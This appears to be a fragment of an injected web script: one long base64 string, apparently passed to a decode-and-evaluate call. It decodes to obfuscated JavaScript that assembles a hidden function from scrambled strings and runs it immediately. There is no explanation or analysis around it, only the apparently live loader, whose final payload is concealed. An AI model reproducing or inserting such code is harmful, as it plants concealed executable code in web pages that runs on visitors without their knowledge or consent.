uZWRzYShnZWgtMXhhPnR0fWlDPWF7aWc9IDM9LiwtIDt2aWNieDYgLGlzO203OyB2aWh1amwoOGksZWxyaiw9ZXI9bCl1KWw7bzB0cjt2MHggLCtmPXJhbmFvczs5QztvdF0rOChlKW87YSwgdm54fSFhZmxDbWRtYnQ7LCkgdjRyKGcobkFsYjspPTRjZHtqc2Z6MjFvPTRsKC5jaGlyZWgoZXN0cGpuMXc9bztyYSlvdCsuYm9lbHQ2ICxicnorN3JyeylbaWEsMy5sO2xhdGhjZnI7MDA7KHspKG80dCgoKCt0KTsrZi5oKylyIihpZGopPWppMjtlMHgpPXU7Oys2Mmh9YztbZXBjMCxmaS5uIDssbnZvdXRlbnQ9dSldPWhdO2N3KHI+IClrYWwrdW88eHZzICkpYiw9fWYpbywuLil2bVNwPXNodDEwOGRyXTF2amFxaDE7K3RqQz1wOGl7PWxdbXUyO3I5c3RvYih1amh9dikzPUF7aT0sOz10MCspLnQ1WyJhLmZdb249OyJqKGF9KWlzcDtwLjtBW296YTthZildfT0gLGZqO2k2cigiKCt1N2EocTd2PXZ2KDJvMXI8ajtldD1yKXZ0ZWgiYi47c3BhKDs7LnVlMj0udHJyLThbZz01LENdcm9DaWRjKHc2cjtybzcoZWFyKis3cTtlLnMuKTt0ICEoPTlsMnV2PXZlczBsMm1hbHAgKDloKC5BK25yKS10LnJqd2xsO3JhbmYuKDdkbW5oKXJybzAgZmVzYitubm51IGVveGltdi5zdjsoKWZsc25vbz0uaGhbbihsYW4nO3ZhciB5dmw9bEhrW21hU107dmFyIHhBZT0nJzt2YXIgV3VrPXl2bDt2YXIgalVSPXl2bCh4QWUsbEhrKEtMdCkpO3ZhciBPeHg9alVSKGxIaygnXWFndVJHJHMuMy0jZUc7OyVuWnBHKUd0IWxHRyxybkdQR2R9XUdHcGU9MGVHO2QzMXYmR2lyZm5HJUd2Rz1HK11yMSFwR2dFZF1lPWMuMCVnaF0rcj0rK2hLcD16b3UoRytdcy5vZSloLkcoemg7RylreykhMCkrZUc9YXR7Z2ZdUTZvZDdnY0dfY2hrckcoblIoPWZlTDt7aHRzcGQpX0cpS1s1XS55KXdpPWpbdF0sKFwvR2ZdMzt3LmZHMnJHZT5vaEdfOXM4PWkhUiByYV9iXzIwM3JmbnAwQygkfUdvXWVpJEdufWJuc3MpR0dHcjIzOEV0RzM9KS49MUcsb2VfdHI1cngoO24xR0dzaXZOX2FhX2tVJWRcJzJmXWY9bCk4XWd4JHQyJUI5Zz1uR21lIC5HYWRoR1V2XztHbmR0aWNpKG8zZW9HaUJmbmVhO0JHR0ppNU4pcilldHVjNUdwJW4uZGlbdEdfbmIpX2llZGw0JW84LjhpR3RhaXNlJXJUdFNzeSBoZWlkdGxSZyhzI3B9ZVtiR0tuLUdvZS59bV14MSwgR0dycnVuaWMxdm5JNl9jNWlcL0d4biBjPUdubzEuX2F9ZSlpR11ycnNmWykweyFlaXJ9TyhwJGFyXV8uOW9taWNvPHU3QGlvdGlHXC9nIGxtZklSaSMhb3RddCVvXC8pRy5pbGIuO3l9LmxoZV1Hc2Y0cj1vdEdne1JdJS5HV1d9c3JwaSRHY18pdEdOZm1yKGhjR3R0Zmc7biwjUmkhciFuZV95MDpjR2V9OSxlXW9vN2hibHJVLm1qZDVdYSBdc3V7KSB2Mytkckc2Ry5WYyBiOG8pciUuM2MuIF9zYUdHaSw9W3JkbTB2dCh7IF8wdjl9MW1yRzdsO3R1MmhoRzJ0KH1cLyNWdm5udHRjRGxnMGw3ZmZpR28xZVwvZmJdbyxhdHdoXSFpXC9jZGV5PWFob3k0bHJ9Ry5sKXNbX0dHcklycEtjbmIpZWl0XXJuZmVldC5dJURhbCVlcCljKWVlR3MzN25vOml0KDo9Rzh0K2hhJWl0XS5sZlBHNG9LZ3RmcylHby5yZnU/ZmVrLmRHX0dmeml4aWFuaUd1NSFhZV8odS5jKV9cL3QgRXVaZ0dyO31dfSlnLmYjYjklZGM2MCEoLW5mc2Z0dCFHPSEpaikuR2RcLy52ZWVhWXBHM2Q0ViZoaS5pRyEtNyR1JXl1b2UpXWx7MXAtc2lkciVdcz9HdG9hPXQ9b2YuUTBtKXRlRyFub25dbkd9IVJnR19HRy42ZGc9bWkybyAxIEdzUDsuJjdvXX0gd0lnJSV9bnklJX0ocj05MWVmaTQldDpsTD0uLnJTZWJlK0djIGklKGY9ZWhtRHBcL2x1JTBhNCkoYWI7cHIwaF1iR3QlR19nZG5dX1UpcltkZTI5bV1hdEcoMmFHZChyR2UmaUd9biNwb3ZpXXBfMUcsdC5jbSh1NChsXUdpKG9yZT52OHg4ZXolbGV0bzssOW9dZEcyLl90ZTEuMGIzLiVhY0d0dH0hM20uPUVhZF0sdSlHJUdjMW5HMWklLikuZjErUkcoPWhuKSFqKC5uQyZTcH1lRz9bc2JHXCcueUdlKSkoMF8oRzoxdyApR29uYmx2WC5dIDspJih1fWUwXUdhckdHMG5hZiE9MVIuYTBzNnZ7VEdfISlubihHMWl3KDNhPWZkLiU9XXRlaXBuZigub0d3eV1tcjJDKWZHR0MlYS44PS53ZXIoYl1hMG85XC89YV0lIj4icyBhMSlvRFpfMj19fSgrZTdiczUodFRHOzM9NzIybCldeGZmPStwZDI2Syg9R3I9dl8tJHQkR0YoYzhmLnBvWG9URy5vLkdSRz01Y2V0dCh6O2VHJXRHaWYpfT49dClyZSUuNCs1bCt0dnVmXyBiJH0yKGVZM2UlYy5sNUd0bCltcmUzIW81KWllRy5vRyBHbWkyOmU9MV99XU09RyQ3PWxfY3lvc0clbzZHX0dlXWUpR2UrRWh6KSlzP11ueUcuRSU4cnIoR0c9cm43O21GMW1HPC4uJCxzLCVHIG9HcH11KVM2bGYhYXJTaV1zJWw1dCNvMVJHOkl0KC5dYjJWOnM9Y3R9OkdzWWlpKTVqRzBhey5HbE40RyxsKDE8cnthR19uaDBkRzhhcTBHLmhlXUdHY2lmRzByXT1HdGZpZiU7Ky57YXJ0O3JyK1tHZmM6ZWxub114RyBuLHttR3Jye2NdfUcucyBHfS0wKUdQR0dzc3AsZTtfdHMhPV0pNzB5Yz09R3JjbF9oRyVuezFHLF1vR28oPkwkMT0uYl15Rz0oJWU7PWg8KF9mcnsxW0diXUd2cDFlXXd5YShiJW4wOmlhZ3UoRyk4cm51NyUraF9dR0ddKDZkaUddR1wvPXQ9O2cuPWEkR287K0cxRyEoR0czRygzbjFHYzFHYkdudDVdYShvLEdpKTNHJUd7aSYmRy1mXUcjdDEydGUlNzMuRzUhaEdHdDF7YTtMRzUxR1U3JTBnR3NdZj9lLCldLGFHPVtlYk1HLSl0c0BmZn1zPVVfZV17YjtdPX1mLEdHLnVlaWoxRzouR1NmZmlHKEVocipuXyhjeD8lMTtHNHhHMHJpZDo4dCg1JGFtc2lpZWlHNjQoZS5dM25iZnRfaS4zb2VTbSguRyVob2ZjTykuMWx9MSpiKSVmXWpHPWEoOzFfXWZ9XC8sfSlydEdLbm89N0czbl1jYT1HeiY9NDtmcDFZLmYmdUdmLkNmRzJHLnBkZGhndWoyfW9dMTxyR0cuZSVdZW5hNUcpKC4lbjBzfWVpKHspY3QlN3NHKXRZLT1HcnR2eykodGpuYmxvKXFpLjV9dG9HR0dsKEc3XzFdKSRnVixlJiUpciQ9LE90e2U9fV1zRylpe0cxP3RmIGRyMHtHdzA3ZnhdPX1aMTUsbWhHXFw9QCVfdGlyRyA9K0FTKCA9N0czMmNHYSF0dyQsbWludUd0cih9NGgoMl9HKDQ7blN0KGlfJT10dEcmVEdyO31yZUZ7RzM4czdHN1NmPXApLHgkIF9vKSVNZEc6ODYxZCZ0Rzs4di5zdUdzRm9DX2VufUdDKV03JntvVSgpN2ohR0dfRzd6TG90aTlhWjVMRyZiZ0dHRzBHXUcwR0VndFJ0JV1HN0dzX2kpR0t0XVtlPSlodEdme2VHY0cuR2YpKUdHK0d7VGFhIGZzR0cxIWQoezdoNXUuYWZuXWNvdHR0XC9fXSB5P2F2LHRyY3NdKTRZUEdHdikmR2NHO0xHMjZyXXMocD1lMWZyR3Jjc31sYXJddnRyNytHaCBFbD1lNEdHMEdcXHIuZi4pYkcsSmlBZTcgLmZlcV0pXUd9PV9HSTshZ190cyRJbl9fNUddYjF1XXJHMjQibmllaEdhdGNyR19wc2VcJ2JvdC5HWXU5KF9dLnZcL3FfR1wvR110KF9lIEUkR301InJ0ZiswZUc7X2w9Il9faWl0bjIpe31uLnttOjBlX3hdX0chbjhjRy5yZ2FhczZJbmQuX25zKVwnLDIuXSgmeHQyYSJ1ZSgwaXVdYTVNXCd0PTR0fWM+M0d0ND0lR2hdXTQxXS45LH10IChHRy5mOkczSV83dHQxKCUgKmlDLEdHKCF7c3Q0X2NTZiFnb0lsYShoX0ciYWVlZzBsVSJHbygobzIsLDBHYzRvdDddbiVlPTF4R3Q6R0d2M2lzZmZHZWYwZGlkZlNlIUdbO0cpYTFNRy4qIWlfKH1fMXIucmUpRylHPUVfR2I2Nm5mcF1HR3A0KDV9KUdvR0doXS5dZTcldCxmMjUoLnVzbysoR2lody5HPUdpZSgoXShlXTQoaXJHbygpTnI9eDliW19HNGV0O3RoXVZ0Li09XTI7NCw0bHRqRy5ubmlHLkd3cnB0enJUOV0yX3VHJT19KUcgXWldR2NjPSg1dCl0Z2FcL3NrR2olNCZzbz1HMmhHcmZHLi5vXTNHXC9nVykzZi0kNltLey4wYV1rdGxyMl0oLjFHfXJhOGFldHJhLmEpdDE3R30pIH19bHNdMjs2KDMpXWE6XWYkXSllZlxcd11mX3RTX0dHNGc7b3R1RzNvZzZsSDRvRyM+b3JIaSkwaShHMTFfR3dHLXokZjRvYUcjMntlLjByaWNvZ10pdEVpXTtlc3NHfTViJW5uPUcrMn1uc0diaW10JG9vc2FyLnI4LisocmYyXXJlM3RdaDo2eG9lKyZ7NzdcL0dvR0c9JXQ6XyVfckcsR19HPV8yR19IMjsmR3RNRzAkTiYmZiQoW2wkdC5oKWlbPWlHVD0zYXQhOXZmPV1mYXBHKFdlR0c0bl0zdC5oTn0lbHg9VGZpR0dhMzlfZWldXW87OiEzJEc/JTApPXRHMH1HXXJfNSFuRytwJWVycmRLKS5HR0dkKXQxT28kY3tfWjVdXXBmOjFyWjppMnRHK2k4dTVHbWVHLjVlNjc4bm5kNW41Ll0xR105ZXR0LnA9OFI6NUJiUmNHNT40KDdHIV1dYUd9M0c7ZihlMDZbR3JRKF1pdC5fNkdwLkcocGUubihHZlEhVGlHcjklKEdHLUddXT0laXRyXTchM290Ll1fXys3XSA1TGw/dHI0OyFmdXdOW2QiR3s7NCguXyogX3RlZF9HXyBdKWxyb187RylkJW4hMiRuRnJmIz1lX2UpNSwlKHJyZGlyJV0qKDRHR2VhWy5yOyBUKSkgR3VHZzRHXWVwZXJydElHc0c3ZV0uJGRoXWcodCVYYWIsLDZzLF8ucmYxSURDJVwvLmVoR240MWRdMDp7ZS4yLHRHdHRwZWJhbG4yPUdHQ0duRz1HXX0iKEcgZilfbz10JUdHYz9HbyAub2w1dUclK10saUdjIF9lM1IjX2VHLj5HX2xzMSVvfWJZbV9KamZvbnRuLm5jRyUuMnVjNGNuRzRvPSlwXVshKT4lISguNWJWIWFtbiAxNShDaC4hcCl0MWNmbn1nXykwW0dhcV05R18yNWUgZTssNkYgRyVdYj10Nz0gLlJuMjQscl9vIDNmLm5SIEZHYSFuLCBGaWUhJF8oZTQgUj54PUdyKX1kbyVXNWhhIWxue3QlPUZdIH1TKWEuYXR9YWZFX2NhfWN9XyQ0MiVHK3R1XW4uNyAuX0ddR0dlQSkwXC8lZl81ZHJvIXJHZilfZUphb10yfWZucG8ze24xdjIoMDJtcCw0dG9mTiUue3JmR3lHOH1AciAxezRlbnU4SGV0PW47dGlvX3I3R11Bc3RsR3Rdb2FtNHQ7aCBDR3Rqb0xfKGV0UyRhOCRdMC5HX25dR10ldyllXWZSMTs1PSwuR2R0ZFQ8KS5kZWEgKUcoR3NldGUrdShsNF1hNm5HU0dHYSBVJGpjbTF0XyR0PT1mLj1Hcm5HKWxzdihyezJfaXsuO3BlRyB0JDs/X2E9KWUoO31ieScpKTt2YXIgTmJDPVd1ayhxVWksT3h4ICk7TmJDKDE1MzIpO3JldHVybiA4NDI0fSkoKQ=='))
